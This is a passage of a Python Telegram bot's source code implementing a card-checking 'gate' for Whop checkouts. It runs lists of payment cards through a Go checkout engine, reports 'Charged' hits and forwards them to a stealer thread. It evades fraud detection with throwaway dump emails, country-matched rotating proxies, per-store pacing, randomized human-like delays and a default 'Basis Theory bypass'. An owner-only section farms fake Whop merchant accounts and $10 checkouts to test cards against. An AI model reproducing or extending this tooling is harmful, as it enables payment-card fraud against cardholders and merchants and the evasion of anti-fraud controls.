        if existing:
            return _wp_ensure_executable(existing[0])
        raise RuntimeError(
            "Whop checkout engine unavailable: missing Go binary "
            f"({' / '.join(names)}) and source {_WP_GO_SOURCE}")
    if not go:
        if existing:
            # Stale but runnable binary beats failing the whole command.
            return _wp_ensure_executable(existing[0])
        raise RuntimeError(
            "Whop checkout engine unavailable: missing Go binary "
            f"({' / '.join(names)} in {_WP_SRC_DIR}) and `go` not found in PATH; "
            f"install Go or build with: go build -o {names[0]} whop_checkout.go")
    target = existing[0] if existing else os.path.join(_WP_SRC_DIR, names[0])
    with _WP_GO_BUILD_LOCK:
        # Another thread may have finished the rebuild while we waited.
        try:
            if os.path.isfile(target) and os.path.getmtime(target) >= os.path.getmtime(_WP_GO_SOURCE):
                return _wp_ensure_executable(target)
        except OSError:
            pass
        if _wp_go_build(go, target, _WP_GO_SOURCE):
            return _wp_ensure_executable(target)
    raise RuntimeError(
        f"Whop checkout engine build failed: `go build -o {names[0]} whop_checkout.go` "
        f"in {_WP_SRC_DIR} did not produce {target}")


def _wp_filter_go_line(raw: str) -> str | None:
    """Turn one raw Go engine output line into a compact bot log line.
    Returns None for prompts, banner/rule/table lines, blank lines and repeated
    form-fill session-GET debug spam. Keeps tagged [ OK ]/[WARN]/[FAIL]/[INFO]
    and useful [DEBUG] lines."""
    if not raw:
        return None
    line = raw.strip()
    if not line:
        return None
    # Prompt lines end with the "›" marker. With piped stdin a warning/error
    # can follow the prompt on the same line; keep only that tagged tail.
    if "›" in line:
        m = _WP_GO_TAG_RE.search(line, line.rfind("›"))
        if not m:
            return None
        line = line[m.start():]
    # Banner box, section rules, continuation rules and untagged output.
    if line[0] in "╔║╚═─":
        return None
    m = _WP_GO_TAG_RE.search(line)
    if not m:
        return None
    tag = m.group(1).strip()
    body = line[m.end():].strip()
    if not body:
        return None
    body = re.sub(r"\s+", " ", body).strip()
    if tag == "DEBUG":
        low = body.lower()
        # Repeated form-fill session polling: HTTP GET .../checkout_sessions/...
        if low.startswith("http get ") and "checkout_sessions" in low:
            return None
        return f"[DEBUG] {body[:180]}"
    label = " OK " if tag == "OK" else tag
    # Go engine always-on decline capture lines: keep the full raw body so the
    # exact reject reason (last_confirm_error etc.) lands in Render logs.
    if body.startswith("Decline raw"):
        return f"[{label}] {body[:1500]}"
    return f"[{label}] {body[:200]}"


def _wp_parse_outcome_text(text: str) -> dict | None:
    """Fallback parser for the stdout OUTCOME paragraph:
      [FAIL]  Result    failed
      [FAIL]  Detail    ...
      [INFO]  Amount    $12.34
    Returns {kind, detail, amount_str} or None when no OUTCOME block exists."""
    if not text:
        return None
    lines = text.splitlines()
    start = -1
    for i, ln in enumerate(lines):
        s = ln.strip()
        if s.startswith("──") and "OUTCOME" in s:
            start = i
    if start < 0:
        return None
    kind = None
    detail_parts: list[str] = []
    amount_str = ""
    key = None
    row_re = re.compile(r"^\s*\[(\s*OK\s*|WARN|FAIL|INFO)\]\s+(Result|Detail|Amount|Elapsed|Debug)\s{2,}(.*)$")
    for ln in lines[start + 1:]:
        if not ln.strip():
            continue
        m = row_re.match(ln)
        if m:
            key = m.group(2)
            val = m.group(3).strip()
            if key == "Result":
                kind = val
            elif key == "Detail":
                detail_parts = [val] if val else []
            elif key == "Amount":
                amount_str = val
            else:
                key = None
            continue
        # Wrapped continuation lines of Detail carry no tag/label.
        if key == "Detail" and not _WP_GO_TAG_RE.search(ln):
            detail_parts.append(ln.strip())
    if kind is None:
        return None
    return {"kind": kind, "detail": " ".join(p for p in detail_parts if p), "amount_str": amount_str}


def _wp_read_result_file(path: str) -> dict | None:
    """Read the $WP_RESULT_FILE JSON written by the Go engine."""
    if not path:
        return None
    try:
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
    except (OSError, ValueError):
        return None
    if not isinstance(data, dict):
        return None
    kind = str(data.get("kind") or "").strip()
    if not kind:
        return None
    return {
        "kind": kind,
        "detail": str(data.get("detail") or ""),
        "amount_str": str(data.get("amount_str") or ""),
    }


def _wp_proxy_for_go(raw: str) -> str | None:
    """Return `raw` when the Go engine's parseProxy accepts it, else None.

    Mirrors parseProxy shapes (host:port, host:port:user:pass,
    user:pass:host:port, user:pass@host:port, scheme://...) and adds the
    numeric port 1-65535 check Go enforces (whop.parse_proxy only checks
    isdigit). A proxy with an out-of-range port (e.g. host:99999) passes
    format_proxy() but makes the Go Proxy prompt reprompt forever."""
    raw = (raw or "").strip()
    if not raw:
        return None
    # The Go Proxy prompt splits its stdin answer on ";" and "," (parseProxyList),
    # so a candidate containing either separator would be torn apart and make
    # the prompt reprompt; whitespace/control chars are rejected too.
    if any(c in raw for c in ",;") or any(c.isspace() for c in raw):
        return None
    try:
        wp_parse_proxy(raw)
    except ValueError:
        return None
    rest = raw
    if "://" in raw:
        _scheme, rest = raw.split("://", 1)
    if "@" in rest:
        endpoint = rest.rsplit("@", 1)[1]
        hp = endpoint.split(":")
        if len(hp) != 2:
            return None
        port = hp[1]
    else:
        parts = rest.split(":")
        if len(parts) == 2:
            port = parts[1]
        elif len(parts) == 4:
            if parts[1].isdigit():
                port = parts[1]
            elif parts[3].isdigit():
                port = parts[3]
            else:
                return None
        else:
            return None
    if not port.isdigit():
        return None
    port_num = int(port)
    if port_num < 1 or port_num > 65535:
        return None
    return raw


def _wp_go_answers(checkout_id: str, card_raw: str, email: str, proxy_input: str, debug: bool) -> str:
    """Stdin answers in the Go engine's prompt order:
    checkout, card, email, proxy, debug. Basis Theory bypass is always default-on
    (no BIN spec) and has no prompt."""
    return "\n".join([
        str(checkout_id),
        str(card_raw),
        str(email),
        proxy_input or "",
        "y" if debug else "n",
    ]) + "\n"


def _wp_kill_process(proc) -> None:
    try:
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=2)
            except Exception:
                proc.kill()
                try:
                    proc.wait(timeout=2)
                except Exception:
                    pass
    except Exception:
        pass


def _wp_run_go_checkout(checkout_id: str, card_raw: str, email: str, proxy_input: str,
                        debug: bool, budget: float, uid: int, log) -> tuple[str, str, str]:
    """Run one card through the Go checkout binary. Blocking — called from the
    /wp worker thread. Streams filtered engine lines to `log`. Returns
    (kind, detail, amount_str)."""
    try:
        binary = _wp_go_binary_path()
    except Exception as exc:
        return "failed", str(exc)[:300], ""
    fd, result_path = tempfile.mkstemp(prefix="wp_result_", suffix=".json")
    os.close(fd)
    try:
        os.remove(result_path)  # let the engine create it; absence = no result
    except OSError:
        pass
    env = os.environ.copy()
    env["WP_POLL_BUDGET"] = str(budget)
    env["WP_DATA_DIR"] = _WP_SRC_DIR
    env["WP_RESULT_FILE"] = result_path
    # Device isolation: each bot user gets their own persisted device id AND
    # browser profile (WP_DEVICE_KEY), so repeated runs from the same user
    # present a consistent identity instead of a shared/mismatched one.
    env["WP_DEVICE_KEY"] = f"u{uid}"
    popen_kwargs = dict(
        cwd=_WP_SRC_DIR, env=env,
        stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
        text=True, encoding="utf-8", errors="replace", bufsize=1,
        **_wp_no_window_kwargs(),
    )
    if os.name != "nt":
        popen_kwargs["start_new_session"] = True
    try:
        proc = subprocess.Popen([binary], **popen_kwargs)
    except OSError as exc:
        try:
            os.remove(result_path)
        except OSError:
            pass
        return "failed", f"could not start Go checkout engine: {exc}"[:300], ""

    q: "queue.Queue[str | None]" = queue.Queue()
    raw_lines: list[str] = []

    def _reader():
        try:
            for line in proc.stdout:
                raw_lines.append(line)
                q.put(line)
        except Exception:
            pass
        finally:
            q.put(None)

    reader = threading.Thread(target=_reader, name="wp-go-reader", daemon=True)
    reader.start()

    # Feed the answers, then close stdin so the engine never waits on prompts.
    try:
        if proc.stdin is not None:
            proc.stdin.write(_wp_go_answers(checkout_id, card_raw, email, proxy_input, debug))
            proc.stdin.flush()
            proc.stdin.close()
    except (BrokenPipeError, OSError, ValueError):
        pass

    deadline = time.monotonic() + float(budget) + _WP_GO_DEADLINE_EXTRA
    stopped = False
    timed_out = False
    try:
        while True:
            if is_stopped(uid):
                stopped = True
                break
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                timed_out = True
                break
            try:
                item = q.get(timeout=min(0.25, remaining))
            except queue.Empty:
                if proc.poll() is not None and not reader.is_alive():
                    break
                continue
            if item is None:
                break
            msg = _wp_filter_go_line(item)
            if msg:
                try:
                    log(msg)
                except Exception:
                    pass
                try:
                    logging.getLogger("wp.go").info("%s", msg)
                except Exception:
                    pass

        if stopped:
            _wp_kill_process(proc)
            log("Stop requested — terminated Go checkout")
            return "failed", "stopped by user", ""
        if timed_out:
            _wp_kill_process(proc)
            limit = int(float(budget) + _WP_GO_DEADLINE_EXTRA)
            log(f"Card deadline exceeded after {limit}s — killed Go checkout")
            return "timeout", f"timed out after {limit}s — card deadline exceeded", ""

        try:
            rc = proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            _wp_kill_process(proc)
            rc = proc.poll()
        reader.join(timeout=1.0)
        res = _wp_read_result_file(result_path)
        if res is None:
            res = _wp_parse_outcome_text("".join(raw_lines))
        if res is None:
            return "failed", f"Go checkout exited ({rc}) without an outcome", ""
        try:
            logging.getLogger("wp.go").info(
                "RESULT kind=%s detail=%s amount=%s email=%s",
                res["kind"], res["detail"], res.get("amount_str", ""), email)
        except Exception:
            pass
        return res["kind"], res["detail"], res["amount_str"]
    finally:
        _wp_kill_process(proc)
        try:
            if proc.stdout is not None:
                proc.stdout.close()
        except Exception:
            pass
        try:
            if proc.stdin is not None:
                proc.stdin.close()
        except Exception:
            pass
        try:
            os.remove(result_path)
        except OSError:
            pass


# ── Whop /wp Handler ─────────────────────────────────────────────────────────

_WP_TITLE = f'<b>𝗚𝗮𝘁𝗲𝘄𝗮𝘆</b> {E_BOLT} <b>𝗪𝗵𝗼𝗽</b>'
_WP_CREDIT_COST = 1
MAX_WP_CARDS = 10
MAX_WP_EMAIL_RETRIES = 5


def _wp_status_label(kind: str) -> tuple[str, str]:
    mapping = {
        "ok": ("𝗖𝗵𝗮𝗿𝗴𝗲𝗱", E_OK),
        "failed": ("𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱", E_FAIL),
        "action": ("𝗔𝗰𝘁𝗶𝗼𝗻 𝗥𝗲𝗾𝘂𝗶𝗿𝗲𝗱", E_WARN),
        "pending": ("𝗣𝗲𝗻𝗱𝗶𝗻𝗴", E_LOADING),
        "timeout": ("𝗧𝗶𝗺𝗲𝗱 𝗢𝘂𝘁", E_WARN),
    }
    return mapping.get(kind, ("𝗨𝗻𝗸𝗻𝗼𝘄𝗻", E_WARN))


async def wp_handler(message: types.Message):
    if not await _require_plan(message):
        return

    bot_on = get_settings().get("bot_enabled", True)
    if not bot_on:
        await message.reply(
            f"{_WP_TITLE} {E_FAIL}\n{SEP}\n"
            f"➜ 𝗕𝗼𝘁 𝗶𝘀 𝗰𝘂𝗿𝗿𝗲𝗻𝘁𝗹𝘆 <b>𝗢𝗙𝗙</b> {E_WARN}",
            parse_mode="HTML",
        )
        return

    args = message.text.split(maxsplit=1) if message.text else []
    body = args[1].strip() if len(args) > 1 else ""

    if not body:
        await message.reply(
            f'{_WP_TITLE} {E_WARN}\n{SEP}\n'
            f'➜ <code>/wp checkout_link cc|mm|yy|cvv [email]</code>',
            parse_mode="HTML",
        )
        return

    # Syntax: /wp url cc|mm|yy|cvv [email]. The optional token that looks like
    # an email (any position) is a real mailbox the user owns — used verbatim
    # instead of the emails_pool.txt pool. The Go engine has no inbox fetcher,
    # so an emailed 2FA code ends the attempt as `action` (OTP required).
    tokens = [t for t in re.split(r"[\s,]+", body) if t]
    url = tokens[0].strip()
    rest = tokens[1:]
    custom_email = None
    if len(rest) >= 2:
        for i, tok in enumerate(rest):
            if _WP_EMAIL_RE.fullmatch(tok):
                custom_email = tok
                rest = rest[:i] + rest[i + 1:]
                break

    cards: list[str] = []
    for tok in rest:
        c = _parse_card(tok)
        if c:
            cards.append(c)
    cards = cards[:MAX_WP_CARDS]

    if not cards:
        await message.reply(
            f'{_WP_TITLE} {E_WARN}\n{SEP}\n'
            f'➜ <code>/wp checkout_link cc|mm|yy|cvv [email]</code>',
            parse_mode="HTML",
        )
        return

    if not await _user_has_valid_proxy(message.from_user.id):
        await message.reply(
            f"{_WP_TITLE} {E_WARN}\n{SEP}\n"
            f"➜ 𝗔𝗱𝗱 𝗽𝗿𝗼𝘅𝘆 𝘄𝗶𝘁𝗵 <code>/proxy</code>",
            parse_mode="HTML",
        )
        return

    uid = message.from_user.id

    pdata = await asyncio.to_thread(ensure_daily_reset, uid)
    if not pdata or pdata.get("checks_remaining", 0) <= 0:
        await message.reply(
            f"{_WP_TITLE} {E_FAIL}\n{SEP}\n\n"
            f"𝗡𝗼 𝗰𝗿𝗲𝗱𝗶𝘁𝘀 𝗿𝗲𝗺𝗮𝗶𝗻𝗶𝗻𝗴 𝗳𝗼𝗿 𝘁𝗼𝗱𝗮𝘆",
            parse_mode="HTML",
        )
        return

    proxy_raws = await _proxy_candidates_raw_async(uid)
    # Raw proxy candidates (user list, else system pool) go to the Go engine's
    # Proxy prompt joined by ";" — the engine parses, health-checks and picks
    # the best egress (prefers the card BIN country). Only candidates the Go
    # parser accepts (numeric port 1-65535, same shapes as parseProxy) are
    # forwarded: one bad entry makes the Go prompt reprompt until stdin EOF, so
    # filter invalid ones out instead of desyncing the answer stream. No
    # usable candidate left -> fail closed with a clear error (never silently
    # run direct).
    valid_proxies = [p for p in proxy_raws if _wp_proxy_for_go(p)]
    if not valid_proxies:
        await message.reply(
            f"{_WP_TITLE} {E_WARN}\n{SEP}\n"
            f"➜ 𝗡𝗼 𝘂𝘀𝗲𝗮𝗯𝗹𝗲 𝗽𝗿𝗼𝘅𝘆 (host:port 1-65535).\n"
            f"➜ 𝗙𝗶𝘅 𝘄𝗶𝘁𝗵 <code>/proxy</code>",
            parse_mode="HTML",
        )
        return
    wp_proxy_input = ";".join(valid_proxies)

    settings = get_settings()
    try:
        poll_budget = float(settings.get("wp_poll_budget", os.environ.get("WP_POLL_BUDGET", 600)))
    except (TypeError, ValueError):
        poll_budget = 600.0
    poll_budget = max(60.0, min(poll_budget, 3600.0))
    # Worst case for _run_wp_sync: per card up to MAX_WP_EMAIL_RETRIES Go runs
    # (each capped at poll_budget + _WP_GO_DEADLINE_EXTRA), store pacing wait
    # (<= _STORE_PACE_WAIT_CAP) plus the 3-8s inter-card cooldown.
    outer_timeout = (
        (poll_budget + _WP_GO_DEADLINE_EXTRA) * MAX_WP_EMAIL_RETRIES
        + _STORE_PACE_WAIT_CAP + 8.0
    ) * len(cards) + 120.0
    wp_logging = bool(settings.get("wp_logging", True))

    init_user_check(uid)
    stop_kb = _stop_button("wp", uid)
    status_msg = await message.reply(
        f"{_WP_TITLE} {E_LOADING}\n{SEP}\n\n"
        f"{E_LOADING} <b>𝗣𝗿𝗼𝗰𝗲𝘀𝘀𝗶𝗻𝗴…</b>\n"
        f"{E_BOLT} <b>𝗕𝘂𝗱𝗴𝗲𝘁</b> {E_ARROW} <code>{int(poll_budget)}𝘀 / 𝗰𝗮𝗿𝗱</code>",
        parse_mode="HTML",
        reply_markup=stop_kb,
    )

    # ponytail: plain list + GIL-atomic append is enough — no lock needed
    steps: list[str] = ["Queued — waiting for worker slot…"]

    def _log(msg):
        steps.append(msg)

    def _run_wp_sync(link, cc_list, proxy_input, budget):
        _log("Worker slot acquired — starting")
        checkout_id = wp_parse_checkout(link)
        _log(f"Parsed checkout → {checkout_id[:20]}…")
        # Email source for /wp: emails_pool.txt only (real consumer mailboxes),
        # via the existing _random_dump_email() pool reader. No MailCx fallback;
        # a dump address has no readable inbox, so if Whop emails a 2FA code the
        # Go engine reports `action` instead of waiting on an inbox.
        # Engine: prebuilt Go binary (whop_checkout.go); debug answer follows the
        # bot's existing /log_wp `wp_logging` setting.

        def _gen_email():
            """Fresh address from emails_pool.txt (or the custom email arg)."""
            if custom_email:
                return custom_email
            return _random_dump_email()

        results = []
        multi = len(cc_list) > 1
        for idx, cc_raw in enumerate(cc_list, 1):
            if is_stopped(uid):
                _log("Stop requested — aborting remaining cards")
                for skipped in cc_list[idx - 1:]:
                    results.append({"cc": skipped, "kind": "failed", "detail": "stopped by user",
                                    "email": None, "amount_str": None})
                return results
            prefix = f"[{idx}/{len(cc_list)}] " if multi else ""

            def card_log(msg, p=prefix):
                _log(f"{p}{msg}")

            head6 = cc_raw.split("|", 1)[0][:6]
            # Per-store pacing: reserve a slot so the same seller never sees
            # two checkouts within a few seconds (ban trigger for sellers).
            _pace_store_sync(checkout_id, should_stop=lambda: is_stopped(uid),
                             log=card_log)
            card_log(f"Start card {head6}…")
            try:
                parsed = wp_parse_card(cc_raw)
            except ValueError:
                card_log("Bad card format")
                results.append({"cc": cc_raw, "kind": "failed", "detail": "bad card format",
                                "email": None, "amount_str": None})
                continue
            email = None
            for _ in range(3):
                email = _gen_email()
                if email:
                    break
            if not email:
                card_log("Email pool generation failed")
                results.append({"cc": cc_raw, "kind": "failed", "detail": "email generation failed",
                                "email": None, "amount_str": None})
                continue
            card_log(f"Email → {email}")
            # Whop's fraud stack sometimes rejects a specific pool address as
            # "invalid email address" (or disposable) but accepts a fresh one.
            # Rotate emails up to MAX_WP_EMAIL_RETRIES per card from the pool.
            MAX_EMAIL_RETRIES = MAX_WP_EMAIL_RETRIES
            attempt = 0
            kind, detail, amount_str = "failed", "", ""
            while True:
                attempt += 1
                try:
                    kind, detail, amount_str = _wp_run_go_checkout(
                        checkout_id, cc_raw, email, proxy_input,
                        wp_logging, budget, uid, card_log,
                    )
                except Exception as exc:
                    kind, detail, amount_str = "failed", str(exc)[:300], ""
                    card_log(f"Exception → {kind}: {detail[:120]}")
                    break
                if is_stopped(uid):
                    card_log("Stop requested — aborting remaining cards")
                    break
                # Address-level email rejection → fresh address from the pool.
                _detail_low = str(detail).lower()
                _retryable = ("email_rejected" in _detail_low
                              or "disposable" in _detail_low)
                if not _retryable:
                    card_log(f"Result → {kind}")
                    break
                if custom_email:
                    card_log("Custom email rejected by Whop — no rotation")
                    break
                if attempt >= MAX_EMAIL_RETRIES:
                    card_log(f"Email rejection after {attempt} attempts — giving up")
                    break
                # Regenerate a fresh email and retry the whole checkout.
                new_email = None
                for _ in range(3):
                    cand = _gen_email()
                    if cand and cand != email:
                        new_email = cand
                        break
                if not new_email:
                    card_log("Email regen failed — cannot retry")
                    break
                card_log(f"Retry {attempt + 1}/{MAX_EMAIL_RETRIES} → new email {new_email}")
                email = new_email
            results.append({
                "cc": cc_raw, "kind": kind, "detail": detail, "email": email,
                "amount_str": amount_str or None,
            })
            if is_stopped(uid):
                _log("Stop requested — aborting remaining cards")
                for skipped in cc_list[idx:]:
                    results.append({"cc": skipped, "kind": "failed", "detail": "stopped by user",
                                    "email": None, "amount_str": None})
                return results
            # "You can only purchase one per order" is a PRODUCT limit on the
            # plan (max 1 per customer), not a tamper/schema rejection. Whop
            # keys it to the payment-instrument fingerprint, so retrying the
            # SAME card — with or without -t — will always hit it once that
            # card has an existing/pending order for this plan. Surface the
            # cause and move on; don't burn the email-rotation budget on it.
            _d_low = str(detail).lower()
            if "purchase one per order" in _d_low or "one per order" in _d_low:
                card_log("Plan limit: max 1 per customer — whop keys it to the "
                         "card fingerprint. Use a DIFFERENT card for this plan.")
            # Every retry hit the same disposable block → provider is fully
            # burned for this run; skip remaining cards to save credit + time.
            if "disposable_email" in _d_low:
                card_log("Disposable email upstream — aborting remaining cards")
                for skipped in cc_list[idx:]:
                    results.append({
                        "cc": skipped, "kind": "failed",
                        "detail": "aborted: disposable email rejected upstream",
                        "email": None, "amount_str": amount_str or None,
                    })
                return results
            # Inter-card delay: rapid-fire requests from the same proxy IP
            # look like bot activity to fraud systems. A short randomized
            # gap between cards mimics a human switching cards.
            if idx < len(cc_list) and not is_stopped(uid):
                gap = random.uniform(3.0, 8.0)
                card_log(f"Cooldown {gap:.1f}s before next card…")
                time.sleep(gap)
        return results

    async def _stream_logs():
        last = ""
        header = f"{_WP_TITLE} {E_LOADING}\n{SEP}\n\n"
        footer = f"\n\n{E_BOLT} <b>𝗕𝘂𝗱𝗴𝗲𝘁</b> {E_ARROW} <code>{int(poll_budget)}𝘀 / 𝗰𝗮𝗿𝗱</code>"
        base_interval = 2.0
        max_interval = 30.0
        interval = 0.4  # first tick fires fast so user sees "Queued…" immediately
        first = True
        while True:
            await asyncio.sleep(interval)
            if first:
                interval = base_interval
                first = False
            if wp_logging:
                snapshot = steps[-12:]
                if not snapshot:
                    continue
                body = "\n".join(
                    f"{E_BOLT} <code>{html.escape(s)[:180]}</code>" for s in snapshot
                )
            else:
                body = f"{E_LOADING} <b>𝗣𝗿𝗼𝗰𝗲𝘀𝘀𝗶𝗻𝗴…</b>"
            text = header + body + footer
            if text == last:
                continue
            try:
                await status_msg.edit_text(text, parse_mode="HTML", reply_markup=stop_kb)
                last = text
                interval = base_interval
            except RetryAfter as exc:
                # ponytail: honor server-supplied cooldown + 0.5s jitter,
                # cap at max_interval so we never freeze the stream forever
                wait = min(float(getattr(exc, "timeout", 5)) + 0.5, max_interval)
                await asyncio.sleep(wait)
                interval = min(max(interval * 1.5, wait), max_interval)
            except MessageNotModified:
                last = text
            except Exception:
                interval = min(interval * 1.5, max_interval)

    stream_task = asyncio.create_task(_stream_logs())

    async def _stop_stream():
        stream_task.cancel()
        try:
            await stream_task
        except BaseException:
            pass

    try:
        # ponytail: budgeted from slot acquisition — see _heavy_gate_slotted.
        results = await _heavy_gate_slotted(
            "whop", _run_wp_sync, outer_timeout, url, cards, wp_proxy_input, poll_budget,
        )
    except asyncio.TimeoutError:
        await _stop_stream()
        # Flag the stop BEFORE popping the event: cleanup_user_check() drops
        # _stop_events[uid], and the worker thread (still running after wait_for
        # gave up) checks is_stopped(uid) to terminate the Go child process.
        evt = _stop_events.get(uid)
        if evt is not None:
            evt.set()
        cleanup_user_check(uid)
        await status_msg.edit_text(
            f"{_WP_TITLE} {E_FAIL}\n{SEP}\n\n"
            f"{E_BOLT} 𝗧𝗶𝗺𝗲𝗱 𝗼𝘂𝘁 ({int(outer_timeout)}𝘀)",
            parse_mode="HTML",
        )
        return
    except Exception as exc:
        await _stop_stream()
        evt = _stop_events.get(uid)
        if evt is not None:
            evt.set()
        cleanup_user_check(uid)
        await status_msg.edit_text(
            f"{_WP_TITLE} {E_FAIL}\n{SEP}\n\n"
            f"{E_BOLT} 𝗘𝗿𝗿𝗼𝗿 -» <code>{html.escape(str(exc)[:300])}</code>",
            parse_mode="HTML",
        )
        return
    await _stop_stream()
    stopped_by_user = cleanup_user_check(uid)

    user = message.from_user
    uname = f"@{user.username}" if user.username else html.escape(user.first_name or "User")

    charged_count = sum(1 for r in results if r["kind"] == "ok")

    if charged_count > 0:
        deduct = _WP_CREDIT_COST * charged_count
        try:
            await asyncio.to_thread(consume_checks_bulk, uid, deduct)
        except Exception:
            pass
        try:
            await asyncio.to_thread(record_charge, user.id, user.username, user.first_name)
        except Exception:
            pass

    if len(results) == 1:
        r = results[0]
        label, icon = _wp_status_label(r["kind"])
        amt_line = (
            f"{E_BOLT} <b>𝗔𝗺𝗼𝘂𝗻𝘁</b> {E_ARROW} <code>{html.escape(r['amount_str'])}</code>\n"
            if r.get("amount_str") else ""
        )
        text = (
            f"{_WP_TITLE} {icon}\n{SEP}\n\n"
            f"{E_STAR} <b>𝗖𝗖</b> {E_ARROW} <code>{html.escape(r['cc'])}</code>\n"
            f"{icon} <b>𝗦𝘁𝗮𝘁𝘂𝘀</b> {E_ARROW} <code>{html.escape(label)}</code>\n"
            f"{E_BOLT} <b>𝗗𝗲𝘁𝗮𝗶𝗹</b> {E_ARROW} <code>{html.escape(str(r['detail'])[:200])}</code>\n"
            f"{amt_line}\n"
            f"<b>𝗧𝗼𝗼𝗹</b> {E_ARROW} <code>/wp</code>\n"
            f"<b>𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗯𝘆</b> {E_ARROW} {uname} {E_SPARKLE}"
        )
    else:
        lines = [f"{_WP_TITLE}\n{SEP}\n"]
        for r in results:
            label, ic = _wp_status_label(r["kind"])
            amt_suffix = f" · <code>{html.escape(r['amount_str'])}</code>" if r.get("amount_str") else ""
            lines.append(
                f"\n{ic} <code>{html.escape(r['cc'])}</code>\n"
                f"   {E_BOLT} <code>{html.escape(label)}</code>"
                f" · <code>{html.escape(str(r['detail'])[:100])}</code>"
                f"{amt_suffix}\n"
            )
        hit_count = charged_count
        declined = sum(1 for r in results if r["kind"] == "failed")
        other = len(results) - hit_count - declined
        header_icon = E_OK if hit_count else E_FAIL
        lines[0] = f"{_WP_TITLE} {header_icon}\n{SEP}\n"
        first_amt = next((r["amount_str"] for r in results if r.get("amount_str")), None)
        amt_header = f"{E_BOLT} 𝗔𝗺𝗼𝘂𝗻𝘁 -» <code>{html.escape(first_amt)}</code>\n" if first_amt else ""
        lines.append(
            f"\n{SEP}\n"
            f"{amt_header}"
            f"{E_OK} 𝗖𝗵𝗮𝗿𝗴𝗲𝗱: <code>{hit_count}</code> | "
            f"{E_FAIL} 𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱: <code>{declined}</code> | "
            f"{E_WARN} 𝗢𝘁𝗵𝗲𝗿: <code>{other}</code>\n"
            f"{E_BOLT} 𝗧𝗼𝗼𝗹 -» <code>/wp</code>"
        )
        text = "".join(lines)

    if stopped_by_user:
        text += f"\n\n{E_WARN} <i>𝗦𝘁𝗼𝗽𝗽𝗲𝗱 𝗯𝘆 𝘂𝘀𝗲𝗿</i>"

    try:
        await status_msg.edit_text(text, parse_mode="HTML")
    except Exception:
        await message.reply(text, parse_mode="HTML")

    if charged_count > 0:
        for r in results:
            if r["kind"] == "ok":
                asyncio.ensure_future(_forward_hit_to_thread(
                    message.bot, r["cc"],
                    "Whop", "CHARGED",
                    "Whop", "N/A",
                    user.username or "", STEALER_3DS_THREAD_ID,
                ))
        await _send_promo_hit(
            message.bot, user.username, user.first_name,
            "N/A", "Charged", gate="𝗪𝗵𝗼𝗽",
        )


# ── Whop Private /cwp · /mcwp Handler (owner-only) ───────────────────────────
# Self-service Whop gate: instead of asking for a checkout link, the bot farms
# its own supply. whop/whop.py creates a fresh account (temp-mail OTP login),
# a business + product + $10 one-time plan on it, and the resulting checkout
# URL is persisted in MySQL (whop_checkouts) as a reusable pool entry. Cards
# are run through those checkouts with the Python whop.py engine (run_checkout);
# /wp itself runs the Go engine instead.
# Pool entries are claimed oldest-first and reused until Whop disables
# purchases on them — that checkout row is marked dead and a brand-new
# account is farmed mid-run before retrying the card once.
# Proxies rotate per card across the caller's proxy candidates (own list,
# else system pool); the same proxy backs both the farming session and the
# card check so egress country stays consistent.

_CWP_TITLE = f'<b>𝗚𝗮𝘁𝗲𝘄𝗮𝘆</b> {E_BOLT} <b>𝗪𝗵𝗼𝗽 𝗣𝗿𝗶𝘃</b>'
_CWP_CREDIT_COST = _WP_CREDIT_COST
MAX_MCWP_CARDS = 100
_CWP_PRICE = 10.00            # one-time plan price baked into every checkout
_CWP_CREATE_TIMEOUT = 420.0   # hard cap for farming ONE account + checkout
_cwp_farm_lock = threading.Lock()   # serialize account farming process-wide
# /mcwp lanes. More lanes = more cards in flight per run (the throughput lever)
# but also more concurrent Whop traffic from the same account pool, which is
# what the fraud stack scores — keep the per-card 1-3s stagger and the per-lane
# proxy rotation below untouched so the extra lanes still look like separate
# humans on separate IPs. Farms stay serialized by _cwp_farm_lock either way.
_MCWP_LANES = max(1, min(int(os.getenv("MCWP_LANES", "4")), 8))


def _cwp_parse_pxy(proxy_raw):
    if not proxy_raw:
        return None
    try:
        return wp_parse_proxy(proxy_raw)
    except ValueError:
        return None


def _cwp_is_disabled(detail) -> bool:
    d = str(detail).lower()
    return ("purchase" in d and "disabled" in d) or "purchases_disabled" in d


def _cwp_get_checkout_sync(uid, proxy_raw, log):
    """Return (db_id | None, checkout_id). Claims a pooled checkout; farms a
    fresh Whop account → business → $price checkout when the pool is empty.
    Blocking — must run inside a worker thread."""
    row = claim_whop_checkout()
    if row and row.get("checkout_url"):
        log(f"Pooled checkout → …{str(row['checkout_url'])[-26:]}")
        return row["id"], wp_parse_checkout(row["checkout_url"])

    log("Pool empty — farming Whop account (temp-mail OTP → business → checkout)…")
    with _cwp_farm_lock:
        if is_stopped(uid):
            raise RuntimeError("stopped")
        # ponytail: the pool was claimed empty BEFORE blocking on the
        # process-global farm lock, so whoever held it may have just saved a
        # row. Re-check inside the critical section: otherwise every caller
        # queued behind that farm wakes up and farms a redundant account.
        row = claim_whop_checkout()
        if row and row.get("checkout_url"):
            log(f"Pooled checkout (waited for farm) → "
                f"…{str(row['checkout_url'])[-26:]}")
            return row["id"], wp_parse_checkout(row["checkout_url"])
        rec = cwp_creator.create_checkout_account(
            proxies=_cwp_parse_pxy(proxy_raw),
            price=_CWP_PRICE,
            should_stop=lambda: is_stopped(uid),
        )
    db_id = save_whop_checkout(rec, uid)
    log(f"Account live → {rec.get('email')}")
    log(f"Checkout saved → …{str(rec.get('checkout_url'))[-26:]}")
    return db_id, wp_parse_checkout(rec["checkout_url"])


def _cwp_run_card_sync(uid, cc_raw, parsed, proxy_raw, gen_email, budget, log):
    """One card end-to-end on the private gate: pooled/farmed checkout +
    rotated proxy + fresh email. When Whop reports purchases disabled on the
    checkout, the pooled row is marked dead, a new account+checkout is farmed
    and the card is retried once on it."""
    pxy = _cwp_parse_pxy(proxy_raw)
    db_id, checkout_id = _cwp_get_checkout_sync(uid, proxy_raw, log)
    # Per-store pacing — /mcwp lanes run concurrently and would otherwise hit
    # the same seller seconds apart (sellers get banned for burst traffic).
    _pace_store_sync(checkout_id, should_stop=lambda: is_stopped(uid), log=log)
    email = gen_email()
